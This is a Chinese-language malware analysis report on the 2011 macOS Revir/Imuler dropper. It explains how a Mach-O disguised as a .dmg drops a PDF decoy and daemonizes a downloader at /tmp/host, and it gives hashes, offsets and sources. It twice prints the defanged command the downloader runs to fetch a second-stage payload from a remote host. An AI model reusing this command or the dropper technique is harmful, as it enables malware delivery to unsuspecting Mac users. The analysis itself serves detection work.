# [sample] macOS Revir（Imuler）伪装 .dmg 扩展名复合释放嵌入式 PDF 诱饵与后台下载木马实样（b1e52289）

* **攻击类型**：macOS 扩展名与文件魔数伪装复合投放器（`OSX.Revir` / `Imuler`） · 真实 Mach-O 二进制冒用 `.dmg` 磁盘映像后缀 + 内嵌 `%PDF-1.5` 诱饵文档即时打开掩护 + 同步释放隐藏守护木马并远程拉取二阶段载荷
* **活跃时间与地区**：2011-07 前后活跃样本（内嵌 PDF 创建时间戳 `2011-07-14 15:22:46 +08:00`；F-Secure 与 Intego 早期披露，Objective-See 归档收录） · 原档案未披露具体感染数量与涉案金额等定量指标
* **涉事软件与样本**：
  * **恶意家族与成员文件**：`OSX.Revir` / `Imuler`；Objective-See 归档包含主样本 `Revir.A/Revir.dmg`（`188,951` 字节，实际为复合 Mach-O）及同家族变体 `Revir.B/Revir`（`28,672` 字节）与 `Revir.C/Revir`（`39,596` 字节）
  * **载荷结构与签名**：主文件 `Revir.dmg` 无 UDIF `koly` 磁盘映像尾标识，文件头为 32 位 i386 Mach-O（魔数 `0xcefaedfe`），**无代码签名**（`signed=false`、无证书、无 `Entitlements`）；内部拼接了外层释放器（`30,400` 字节，源码路径 `/Users/River/Desktop/Picture 2/TMacControl/main.m`）、内嵌二阶段木马（`10,436` 字节，落地路径 `/tmp/host`）及 `%PDF-1.5` 诱饵文档（`148,115` 字节）
  * **外联下载 URL 与落地路径（已去活）**：`curl -o /tmp/updtdata  hxxp://tarmu[.]narod[.]ru/cdmax`（临时路径含 `/tmp`、`/tmp/host`、`/tmp/updtdata`、`.pdf`）
  * **SHA-256 哈希**：
    * 主样本 `Revir.dmg`：`b1e52289977e72ef905e07cbec8a7fbb72706fd2450aadb90acaf5377c0be8ef`
    * 同归档变体 `Revir.B/Revir`：`2947ca46a097d1a265d3206f788d843fb0bf685fea4aec0ecab9edf2284889d5`
    * 同归档变体 `Revir.C/Revir`：`3dd907d95584ea7b0d71244abd1092f08876b4d9f16d48f1d8f1738ddadbd7f3`
    * Objective-See 加密归档 `Revir.zip`（`166,669` 字节）：`5516e5f4999ba75edaad4e860b9b4df1966c44101fa9d4f1b0d2e5a8046d7fc8`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.Revir-Imuler_b1e52289977e_Revir.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.Revir-Imuler_b1e52289977e72ef.dmg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以 `.dmg` 后缀或图像/文档名义投递无签名可执行体

* **行为序列与强迫交互**：
  1. 攻击者将实质为 32 位 Mach-O 可执行程序的 `Revir.dmg` 伪装为磁盘映像或文档载体投递给 macOS 目标（Intego 同期报告亦指出 `Revir/Imuler` 变体常伪装为图片或文档载体传播）。
  2. 样本不弹窗索要开机密码，也不主动触发 TCC 隐私授权弹窗，完全依靠文件扩展名与图标外观诱骗受害者双击运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段外部消息或网页诱导话术（复合体末尾内嵌的 `%PDF-1.5` 诱饵文件元数据记录 `/Creator` 为 `WPS Office 个人版`、`/CreationDate` 为 `2011-07-14 15:22:46 +08:00`）。

#### 阶段 2：读取自身末尾片段，同时释放嵌入式 PDF 诱饵与木马本体

* **行为序列与强迫交互**：
  1. 外层释放器（`TMacControl`）启动后，先通过 `fopen`、`fseek` 与 `fread` 打开自身可执行文件并测量文件总长度（二进制日志字符串依次记录 `"start! "` -> `"open files... "` -> `"get the size of file... "` -> `"release files... "`）。
  2. 随后将自身尾部嵌合的 `148,115` 字节 `%PDF-1.5` 文档数据写入 `/tmp/` 下临时 `.pdf` 文件（`"release picture file... "`），并将偏移 `0x76c0` 处的 `10,436` 字节内层 Mach-O 可执行体释放至 `/tmp/host`（`"release trojan file... "`）。
  3. 文件关闭并赋权（`chmod`）后，外层释放器在前台调用系统 `open` 打开该临时 PDF 文档向受害者展示诱饵内容（`"display the picture "`），掩盖后台恶意投放动作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段对话文案（由释放器自动拉起临时 PDF 文档作为视觉掩护）。

#### 阶段 3：脱离终端守护化启动 `/tmp/host` 并远程拉取二阶段载荷

* **行为序列与强迫交互**：
  1. 展示诱饵的同时，外层释放器执行 `"load trojan "` 并调用 `fork`、`setsid`、`umask`、`chdir`（`_init_daemon`）与 `_system$UNIX2003` 在后台守护化运行 `/tmp/host`。
  2. 内层 `/tmp/host` 可执行体内置 `_CheckNetWorkWithCurl()` 与 `_init_daemon()` 函数，直接通过系统 shell 执行 `curl -o /tmp/updtdata  hxxp://tarmu[.]narod[.]ru/cdmax` 拉取远端二阶段木马。
  3. **静态取证边界说明**：远端 `cdmax` 载荷未随本地 `Revir.dmg` 一并落盘，F-Secure 与 Intego 家族分析指出该序列后门用于文档窃密与截屏回传，而本地字节实证完整锁定至 `curl` 下载触发点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **单文件三段式自拼接复合结构（实测字节偏移定位自 `Revir.dmg`，总长 `188,951` 字节）**：
  * **第 1 段（`0x00000`–`0x076BF`，`30,400` 字节）**：外层 32 位 Mach-O 释放器（`TMacControl`），链接 `Cocoa.framework` 与 `libSystem.B.dylib`，调试路径为 `/Users/River/Desktop/Picture 2/TMacControl/main.m`。
  * **第 2 段（`0x076C0`–`0x09F83`，`10,436` 字节）**：内嵌 32 位 Mach-O 下载木马（释放至 `/tmp/host`），文件头魔数同为 `0xcefaedfe`，链接 `libstdc++.6.dylib` 与 `libSystem.B.dylib`。
  * **第 3 段（`0x09F84`–`0x2E217`，`148,115` 字节）**：内嵌 `%PDF-1.5` 诱饵文档（`%%EOF` 终止），生成工具信息为 `Creator: WPS Office 个人版`、`Producer: PDFlib 7.0.3 (C++/Win32)`、`CreationDate: D:20110714152246+08'00'`。
* **关键执行流字符串与去活远程下载命令（实测字节提取）**：
  ```text
  # 外层释放器运行轨迹与释放目标（偏移 0x0–0x76BF）
  start!  -> open files...  -> get the size of file...  -> release files...
  release picture file...  -> release trojan file...  -> close files...
  display the picture  -> load trojan  -> /tmp/host

  # 内层 /tmp/host 执行指令与函数符号（偏移 0x76C0–0x9F83，域名已去活）
  __Z20CheckNetWorkWithCurlv / __Z11init_daemonv / _main
  curl -o /tmp/updtdata  hxxp://tarmu[.]narod[.]ru/cdmax
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立抓取网页正文（以下外部分析链接源自本地 Objective-See 归档内附 `readme.txt` 原文记录）：
    * [F-Secure: Trojan-Dropper:OSX/Revir.A Description](https://www.f-secure.com/v-descs/trojan-dropper_osx_revir_a.shtml)
    * [Intego Mac Security Blog: New Version of Imuler Trojan Horse Masquerades as Image Files](https://www.intego.com/mac-security-blog/new-version-of-imuler-trojan-horse-masquerades-as-image-files/)
* **真实下载样本**：
  * **来源池**：Objective-See 公开样本归档（密码 `infect3d`） · 主样本 `Revir.dmg` SHA-256：`b1e52289977e72ef905e07cbec8a7fbb72706fd2450aadb90acaf5377c0be8ef`（归档 `Revir.zip` SHA-256：`5516e5f4999ba75edaad4e860b9b4df1966c44101fa9d4f1b0d2e5a8046d7fc8`；同包变体 `Revir.B`、`Revir.C` 哈希见前文清单）
  * **本地样本总库原始归档**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.Revir-Imuler_b1e52289977e_Revir.zip`
  * **本地样本总库解包实样**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.Revir-Imuler_b1e52289977e72ef.dmg`
  * **本地历史归档路径**：[Revir.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b1e52289977e72ef/Revir.dmg)（原始归档：`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\Revir.zip`）
